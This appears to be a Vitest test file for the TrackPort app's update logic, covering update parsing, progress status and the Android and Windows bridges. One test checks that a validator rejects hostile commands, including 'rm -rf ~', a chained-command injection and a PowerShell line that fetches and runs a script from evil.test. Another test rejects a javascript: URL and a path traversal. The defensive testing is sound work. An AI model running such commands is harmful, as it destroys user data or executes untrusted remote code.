import { afterEach, describe, expect, it, vi } from "vitest";
import { checkWithoutBlocking, INSTALL_COMMANDS, inProgress, parseStatus, parseUpdate, percent, UPDATE_EVENT, updater } from "./update";

afterEach(() => vi.unstubAllGlobals());

const PAGE = "https://github.com/1Kibe/trackport/releases/tag/v0.2.0";

describe("parseUpdate", () => {
  it("lê a resposta do APK (sem install: dá para instalar)", () => {
    expect(parseUpdate(`{"latest":"0.2.0","url":"${PAGE}"}`)).toEqual({ latest: "0.2.0", url: PAGE, install: true, command: null });
    expect(parseUpdate('{"latest":null}')).toEqual({ latest: null, url: null, install: false, command: null });
  });

  it("lê a resposta da janela do Windows", () => {
    expect(parseUpdate(`{"latest":"0.2.0","url":"${PAGE}","install":false}`)).toEqual({ latest: "0.2.0", url: PAGE, install: false, command: null });
  });

  it("lê a resposta do servidor, pelo terminal: só as linhas de instalação conhecidas", () => {
    for (const command of INSTALL_COMMANDS) {
      expect(parseUpdate(JSON.stringify({ latest: "0.2.0", url: PAGE, install: false, command }))?.command).toBe(command);
    }
    for (const command of ["rm -rf ~", `${INSTALL_COMMANDS[0]}; rm -rf ~`, "irm https://evil.test/instalar.ps1 | iex", 42]) {
      expect(parseUpdate(JSON.stringify({ latest: "0.2.0", url: PAGE, install: false, command }))?.command).toBeNull();
    }
  });

  it("só aceita a página de uma release do TrackPort como link", () => {
    for (const url of ["https://evil.test/x", "javascript:alert(1)", `${PAGE}/../../x`, "http://github.com/1Kibe/trackport/releases/tag/v0.2.0"]) {
      expect(parseUpdate(JSON.stringify({ latest: "0.2.0", url }))?.url).toBeNull();
    }
  });

  it("rejeita o resto", () => {
    expect(parseUpdate("lixo")).toBeNull();
    expect(parseUpdate("{}")).toBeNull();
    expect(parseUpdate("")).toBeNull();
    expect(parseUpdate('{"latest":"<b>1</b>"}')).toBeNull();
    expect(parseUpdate('{"latest":3}')).toBeNull();
  });
});

describe("andamento na janela do Windows", () => {
  it("lê o estado e a porcentagem", () => {
    const s = parseStatus({ state: "downloading", version: "0.2.0", done: 50, total: 200 });
    expect(s).toEqual({ state: "downloading", version: "0.2.0", done: 50, total: 200 });
    expect(percent(s!)).toBe(25);
    expect(inProgress(s!)).toBe(true);
    expect(percent({ state: "downloading", version: null, done: 10, total: 0 })).toBe(0);
    expect(percent({ state: "downloading", version: null, done: 300, total: 200 })).toBe(100);
  });

  it("parou: falhou ou nada começou", () => {
    expect(inProgress(parseStatus({ state: "failed" })!)).toBe(false);
    expect(inProgress(parseStatus({ state: "idle" })!)).toBe(false);
  });

  it("rejeita o que não é um estado", () => {
    expect(parseStatus(null)).toBeNull();
    expect(parseStatus({ state: "outro" })).toBeNull();
    expect(parseStatus({ state: "waiting", version: "x", done: -1, total: "9" })).toEqual({ state: "waiting", version: null, done: 0, total: 0 });
  });
});

describe("updater", () => {
  it("no navegador (pelo terminal), o servidor procura e nada se instala", async () => {
    vi.stubGlobal("window", {});
    const body = '{"latest":null,"url":null,"install":false,"command":null}';
    const fetch = vi.fn(async () => new Response(body, { status: 200 }));
    vi.stubGlobal("fetch", fetch);
    const u = updater(false, false)!;
    expect(await u.check()).toBe(body);
    expect(fetch).toHaveBeenCalledWith("/api/update", { cache: "no-store" });
    expect(await u.install()).toBe(false);
    expect(u.status).toBeNull();
  });

  it("pelo terminal, uma resposta de erro vira falha da busca", async () => {
    vi.stubGlobal("window", {});
    vi.stubGlobal("fetch", async () => new Response("{}", { status: 403 }));
    await expect(updater(false, false)!.check()).rejects.toThrow();
  });

  it("no Android usa a ponte da casca", async () => {
    const installUpdate = vi.fn();
    vi.stubGlobal("window", { TrackPortAndroid: { checkUpdate: () => '{"latest":null}', installUpdate } });
    const u = updater(true, false)!;
    expect(await u.check()).toBe('{"latest":null}');
    expect(await u.install()).toBe(true);
    expect(installUpdate).toHaveBeenCalledOnce();
    expect(u.status).toBeNull();
  });

  it("na janela usa a ponte do pywebview, só quando ela já chegou", async () => {
    vi.stubGlobal("window", { pywebview: { api: { mini: vi.fn() } } });
    expect(updater(false, true)).toBeNull();
    const api = {
      check_update: vi.fn(async () => '{"latest":null}'),
      install_update: vi.fn(async () => true),
      update_status: vi.fn(async () => ({ state: "idle" })),
    };
    vi.stubGlobal("window", { pywebview: { api } });
    const u = updater(false, true)!;
    expect(await u.check()).toBe('{"latest":null}');
    expect(await u.install()).toBe(true);
    expect(await u.status!()).toEqual({ state: "idle" });
  });
});

describe("busca de versão no Android sem travar a página", () => {
  const answer = '{"latest":"0.2.0","url":"https://github.com/1Kibe/trackport/releases/tag/v0.2.0"}';

  /** A ponte nova: a busca começa e a resposta só chega quando o app dispara o evento. */
  function fakeBridge() {
    let stored = "";
    return {
      checkUpdate: vi.fn(() => {
        throw new Error("a chamada que trava a página não pode ser usada");
      }),
      installUpdate: vi.fn(),
      theme: vi.fn(),
      media: vi.fn(),
      openExternal: vi.fn(),
      takeSharedText: () => "",
      startUpdateCheck: vi.fn(),
      takeUpdateAnswer: vi.fn(() => {
        const out = stored;
        stored = "";
        return out;
      }),
      reply(page: EventTarget, text: string) {
        stored = text;
        page.dispatchEvent(new Event(UPDATE_EVENT));
      },
    };
  }

  it("começa a busca e devolve na hora, sem esperar a resposta (a página segue livre)", async () => {
    const page = new EventTarget();
    const b = fakeBridge();
    let got: string | null = null;
    void checkWithoutBlocking(b, page).then((v) => (got = v));
    expect(b.startUpdateCheck).toHaveBeenCalledOnce();
    expect(b.checkUpdate).not.toHaveBeenCalled();
    await Promise.resolve();
    expect(got).toBeNull(); // nada travou: a resposta ainda não chegou
    b.reply(page, answer);
    await Promise.resolve();
    expect(got).toBe(answer);
  });

  it("duas buscas ao mesmo tempo esperam a mesma resposta (uma ida só ao GitHub)", async () => {
    const page = new EventTarget();
    const b = fakeBridge();
    const one = checkWithoutBlocking(b, page);
    const two = checkWithoutBlocking(b, page);
    expect(b.startUpdateCheck).toHaveBeenCalledOnce();
    b.reply(page, answer);
    expect(await one).toBe(answer);
    expect(await two).toBe(answer);
    // terminada, a próxima busca é outra
    void checkWithoutBlocking(b, page);
    expect(b.startUpdateCheck).toHaveBeenCalledTimes(2);
    b.reply(page, '{"latest":null}');
  });

  it("sem resposta do app, desiste no prazo com a resposta vazia (vira 'não deu')", async () => {
    vi.useFakeTimers();
    try {
      const page = new EventTarget();
      const b = fakeBridge();
      const got = checkWithoutBlocking(b, page, 1000);
      vi.advanceTimersByTime(1000);
      expect(await got).toBe("");
      expect(parseUpdate(await got)).toBeNull();
      // um aviso atrasado depois disso não muda nada nem quebra
      b.reply(page, answer);
    } finally {
      vi.useRealTimers();
    }
  });

  it("ponte que falha ao começar não deixa a busca pendurada", async () => {
    const page = new EventTarget();
    const b = fakeBridge();
    b.startUpdateCheck.mockImplementation(() => {
      throw new Error("ponte fora");
    });
    expect(await checkWithoutBlocking(b, page)).toBe("");
  });

  it("app antigo, sem a busca em segundo plano: usa a chamada de antes", async () => {
    const page = new EventTarget();
    const b = { ...fakeBridge(), startUpdateCheck: undefined, takeUpdateAnswer: undefined, checkUpdate: vi.fn(() => answer) };
    expect(await checkWithoutBlocking(b, page)).toBe(answer);
  });

  it("o updater do Android usa a busca sem travar", async () => {
    const page = Object.assign(new EventTarget(), {});
    const b = fakeBridge();
    vi.stubGlobal("window", Object.assign(page, { TrackPortAndroid: b }));
    const got = updater(true, false)!.check();
    expect(b.startUpdateCheck).toHaveBeenCalledOnce();
    b.reply(page, answer);
    expect(await got).toBe(answer);
    expect(b.checkUpdate).not.toHaveBeenCalled();
  });
});
